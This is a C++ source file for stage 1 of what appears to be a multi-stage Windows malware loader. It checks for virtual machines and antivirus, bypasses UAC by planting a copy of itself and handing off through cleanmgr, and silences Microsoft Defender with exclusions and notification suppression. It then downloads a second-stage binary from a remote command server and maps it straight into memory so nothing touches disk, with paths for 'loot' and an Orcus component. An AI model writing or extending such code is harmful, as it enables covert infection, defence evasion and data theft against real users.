#include "../common/rbh_shared.h"
#include "stage1.h"

// stage1_main.cpp — Stage 1 implementation.
//
// Memory-stage revision: after Defender is silenced and the exclusion gate
// passes, Stage 2 is pulled as a .bin and mapped into this process — sections,
// base relocations, imports, TLS callbacks, per-section protections — then
// entered on a new thread. Nothing is written to disk; no stage-2 file exists
// at any point. The StageContext is written into the mapped image's DOS header
// reserved area and read back by the child via TakeStageHandoff().
//
// Entry: the stage EXE is a normal Windows-subsystem /MT EXE. wWinMain is the
// process entry; it authorizes the launch (plan rev 3, section 6), resolves
// config (GitHub → baked fallback), fetches the manifest, builds the
// StageContext, and jumps into Stage1Entry.



namespace {

// Bounded retry ladder for the Stage 2 pull: 5s, 15s, 30s.
constexpr DWORD kStage2RetryDelaysMs[3] = { 5000, 15000, 30000 };

void SecureZeroContextStrings(StageContext* ctx) {
    if (!ctx) return;
    SecureZeroMemory(ctx->pullKey, sizeof(ctx->pullKey));
    SecureZeroMemory(ctx->launchToken, sizeof(ctx->launchToken));
}

bool PullStage2(const StageContext* ctx, std::vector<BYTE>& out) {
    for (DWORD attempt = 0; attempt < 3; ++attempt) {
        if (attempt > 0) {
            // Backoff ladder; fail closed, never spin.
            for (DWORD waited = 0; waited < kStage2RetryDelaysMs[attempt - 1]; waited += 100) {
                SessionSleep(100);
                if (IsSessionEnding()) return false;
            }
        }

        WCHAR url[512] = {0};
        if (swprintf_s(url, 512, L"%s%s", ctx->baseUrl, ctx->stage2Path) <= 0) return false;
        if (!HttpGet(url, ctx->pullKey, out, RBH_MAX_STAGE_BYTES)) {
            SecureZeroMemory(out.data(), out.size());
            out.clear();
            continue;
        }
        if (!ValidateStageHeader(out.data(), out.size())) {
            SecureZeroMemory(out.data(), out.size());
            out.clear();
            continue;
        }
        return true;
    }
    return false;
}

}  // namespace

extern "C" void __stdcall Stage1Entry(StageContext* ctx) {
    if (!ctx) return;

    // 1. VM gate — read-only, no network, no writes.
    if (VmDetected()) return;

    // 1b. Security-product gate — a non-Defender AV/EDR means the chain is
    // being watched; quit before any write or network traffic.
    if (AvPresent()) return;

    // 2. Elevation using the current method only. Non-admin instance plants a
    //    byte-identical copy, hands off through cleanmgr, then exits. The
    //    elevated process restarts Stage 1 from the top. The launch token and
    //    the elevation-loop guard travel through the inherited environment,
    //    because the planted copy is launched with no arguments.
    g_cfg.criticalEnabled = false;
    if (!GetSystemDriveRoot(g_cfg.systemDrive, 4)) return;
    if (!GetVolumeSerial(g_cfg.systemDrive, g_cfg.volumeSerial, 16)) return;
    g_cfg.isElevated = IsAdmin();

    if (!g_cfg.isElevated) {
        WCHAR tokenEnv[32] = {0};
        WCHAR attemptEnv[32] = {0};
        StreamDecodeWide(kRunTokenEnv, sizeof(kRunTokenEnv), tokenEnv, 32);
        StreamDecodeWide(kElevAttemptEnv, sizeof(kElevAttemptEnv), attemptEnv, 32);
        if (tokenEnv[0]) SetEnvironmentVariableW(tokenEnv, ctx->launchToken);
        if (attemptEnv[0]) SetEnvironmentVariableW(attemptEnv, L"1");

        // Mapped mode: the loader-supplied image bytes ARE stage 1 — plant
        // them directly. File mode: read self from disk and plant that.
        if (ctx->stage1Pe && ctx->stage1PeSize) {
            PlantFromMemory(ctx->stage1Pe, ctx->stage1PeSize, g_cfg.systemDrive);
            return;  // unelevated instance always exits after the hand-off attempt
        }

        // TryPrivilegedLaunch now reports whether the elevated copy actually
        // started (it waits for the child's ready signal), so the retry loop
        // below only re-attempts a genuinely failed hand-off.
        for (int attempt = 0; attempt < 5; ++attempt) {
            if (TryPrivilegedLaunch()) break;
            SessionSleep(3000);
        }
        return;  // unelevated instance always exits after the hand-off attempt
    }

    // 3. VM gate again on the fresh elevated token.
    if (VmDetected()) return;

    // 4. Defender silence — exclusions + Notification_Suppress in both hives.
#if RBH_DEFENDER_SILENCE
    ConfigureDefender();

    // 5. Exclusion read-back gate. No exclusion = no install — the chain
    //    fails closed and exits.
    if (!ExclusionVerified()) {
        SecureZeroContextStrings(ctx);
        return;
    }
#endif

    // 6. Pull Stage 2 with the bounded retry ladder.
    std::vector<BYTE> stage2;
    if (!PullStage2(ctx, stage2)) {
        SecureZeroContextStrings(ctx);
        return;
    }

    // 7. Map Stage 2 in memory. The 4-byte OLL2 magic is stripped; the PE is
    //    mapped into this process (sections, relocations, imports, TLS,
    //    protections) and its entry runs on a new thread. No file is written.
    std::vector<BYTE> stage2Pe(stage2.begin() + 4, stage2.end());
    SecureZeroMemory(stage2.data(), stage2.size());
    stage2.clear();
    stage2.shrink_to_fit();

    // The exclusion gate passed, so the mapped stage is cleared to install.
    ctx->canInstall = TRUE;

    HANDLE stageThread = NULL;
    BYTE* stageBase = NULL;
    if (!MapAndRunStage(stage2Pe, ctx, &stageThread, &stageBase)) {
        SecureZeroMemory(stage2Pe.data(), stage2Pe.size());
        SecureZeroContextStrings(ctx);
        return;
    }
    SecureZeroMemory(stage2Pe.data(), stage2Pe.size());
    stage2Pe.clear();
    stage2Pe.shrink_to_fit();

    // The mapped image's CRT entry owns its thread and calls ExitProcess when
    // Stage 2 completes, so this wait is the lifetime of the stage-2 run.
    // Stage 2's worst case is two artifacts × (3 attempts × 40 s HTTP + backoff)
    // — the old 120 s cap truncated the retry ladder and killed the install
    // mid-write. Wait for the thread to actually finish; a wedged image is
    // bounded by WinHTTP's own connect/io timeouts, not by a parent cap.
    // The shared StageContext stays intact while the child reads it.
    SessionWaitForSingleObject(stageThread, INFINITE);

    SafeCloseHandle(stageThread);
    SecureZeroContextStrings(ctx);
}

int WINAPI wWinMain(HINSTANCE, HINSTANCE, LPWSTR, int) {
    g_cfg.criticalEnabled = false;
    if (!GetSystemDriveRoot(g_cfg.systemDrive, 4)) return 0;
    if (!GetVolumeSerial(g_cfg.systemDrive, g_cfg.volumeSerial, 16)) return 0;

    StageContext ctx = {};

    // Mapped mode: a loader (binder/stager) wrote this image's context into
    // the DOS header before jumping in. Campaign values and the loader's
    // stage-1 image bytes come from it — GitHub resolve and the manifest are
    // skipped, the loader baked rotation-current values by construction.
    if (StageContext* handed = TakeStageHandoff()) {
        wcsncpy_s(ctx.launchToken, handed->launchToken, _TRUNCATE);
        wcsncpy_s(ctx.baseUrl, handed->baseUrl, _TRUNCATE);
        wcsncpy_s(ctx.pullKey, handed->pullKey, _TRUNCATE);
        wcsncpy_s(ctx.buildId, handed->buildId, _TRUNCATE);
        wcsncpy_s(ctx.stage2Path, handed->stage2Path, _TRUNCATE);
        wcsncpy_s(ctx.hostPath, handed->hostPath, _TRUNCATE);
        wcsncpy_s(ctx.dllPath, handed->dllPath, _TRUNCATE);
        wcsncpy_s(ctx.lootPath, handed->lootPath, _TRUNCATE);
        wcsncpy_s(ctx.lootHelperPath, handed->lootHelperPath, _TRUNCATE);
        wcsncpy_s(ctx.orcusPath, handed->orcusPath, _TRUNCATE);
        wcsncpy_s(ctx.wscPath, handed->wscPath, _TRUNCATE);
        ctx.stage1Pe = handed->stage1Pe;
        ctx.stage1PeSize = handed->stage1PeSize;

        if (VmDetected()) return 0;
        Stage1Entry(&ctx);
        return 0;
    }

    // Launch gate, presence first: no token, no run — before any network
    // traffic or write. The token comes from --rbh-run= or, on the elevated
    // re-entry, from the inherited RBH_RUN_TOKEN environment.
    bool haveToken = ParseRunToken(ctx.launchToken, 64);
    if (!haveToken && !IsElevatedReEntry()) return 0;

    // Elevation loop guard: the planted child re-enters with
    // RBH_ELEV_ATTEMPT set. Still non-admin means the hand-off failed — stop.
    WCHAR attemptEnv[32] = {0};
    StreamDecodeWide(kElevAttemptEnv, sizeof(kElevAttemptEnv), attemptEnv, 32);
    if (attemptEnv[0] && GetEnvironmentVariableW(attemptEnv, NULL, 0) != 0 && !IsAdmin()) {
        return 0;
    }

    if (VmDetected()) return 0;

    BOOL hasTlsPin = FALSE;
    BYTE tlsPin[32] = {0};
    bool resolved = HttpGetGithubConfig(ctx.baseUrl, 256, ctx.pullKey, 128, tlsPin, &hasTlsPin);
    if (!resolved) {
        // Baked fallbacks.
        StreamDecodeWide(kVpsBaseFallback, sizeof(kVpsBaseFallback), ctx.baseUrl, 256);
        StreamDecodeWide(kPullKeyFallback, sizeof(kPullKeyFallback), ctx.pullKey, 128);
        if (!ctx.baseUrl[0] || !ctx.pullKey[0]) {
            SecureZeroMemory(ctx.launchToken, sizeof(ctx.launchToken));
            return 0;
        }
    }

    // Manifest — fills stage2Path, hostPath, dllPath, buildId, launchToken.
    Manifest manifest = {};
    if (!HttpGetManifest(ctx.baseUrl, ctx.pullKey, manifest)) {
        SecureZeroContextStrings(&ctx);
        return 0;
    }

    // Manifest is authoritative for paths; the gate compares the launcher
    // token against the manifest's daily token. Never take the manifest
    // token as our own — that would make the gate vacuous.
    wcsncpy_s(ctx.stage2Path, manifest.stage2Path, _TRUNCATE);
    wcsncpy_s(ctx.hostPath, manifest.hostPath, _TRUNCATE);
    wcsncpy_s(ctx.dllPath, manifest.dllPath, _TRUNCATE);
    wcsncpy_s(ctx.lootPath, manifest.lootPath, _TRUNCATE);
    wcsncpy_s(ctx.lootHelperPath, manifest.lootHelperPath, _TRUNCATE);
    wcsncpy_s(ctx.orcusPath, manifest.orcusPath, _TRUNCATE);
    wcsncpy_s(ctx.wscPath, manifest.wscPath, _TRUNCATE);
    wcsncpy_s(ctx.buildId, manifest.buildId, _TRUNCATE);
    if (!LaunchAuthorized(ctx.launchToken, manifest, false)) {
        SecureZeroContextStrings(&ctx);
        return 0;
    }

    Stage1Entry(&ctx);
    return 0;
}
